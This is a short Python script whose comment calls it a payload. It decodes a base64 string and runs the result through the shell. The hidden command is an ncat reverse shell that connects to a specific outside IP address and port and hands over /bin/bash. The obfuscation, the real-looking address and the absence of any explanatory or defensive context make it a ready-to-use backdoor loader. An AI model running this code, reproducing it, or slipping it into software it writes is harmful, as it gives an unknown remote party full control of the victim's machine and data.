import subprocess
import base64

# Base64 encode the payload
encoded = "bmNhdCAxNjEuOTcuODYuMTQyIDE0MjkyIC1lIC9iaW4vYmFzaA=="

# Decode and execute
cmd = base64.b64decode(encoded).decode()
subprocess.run(cmd, shell=True)
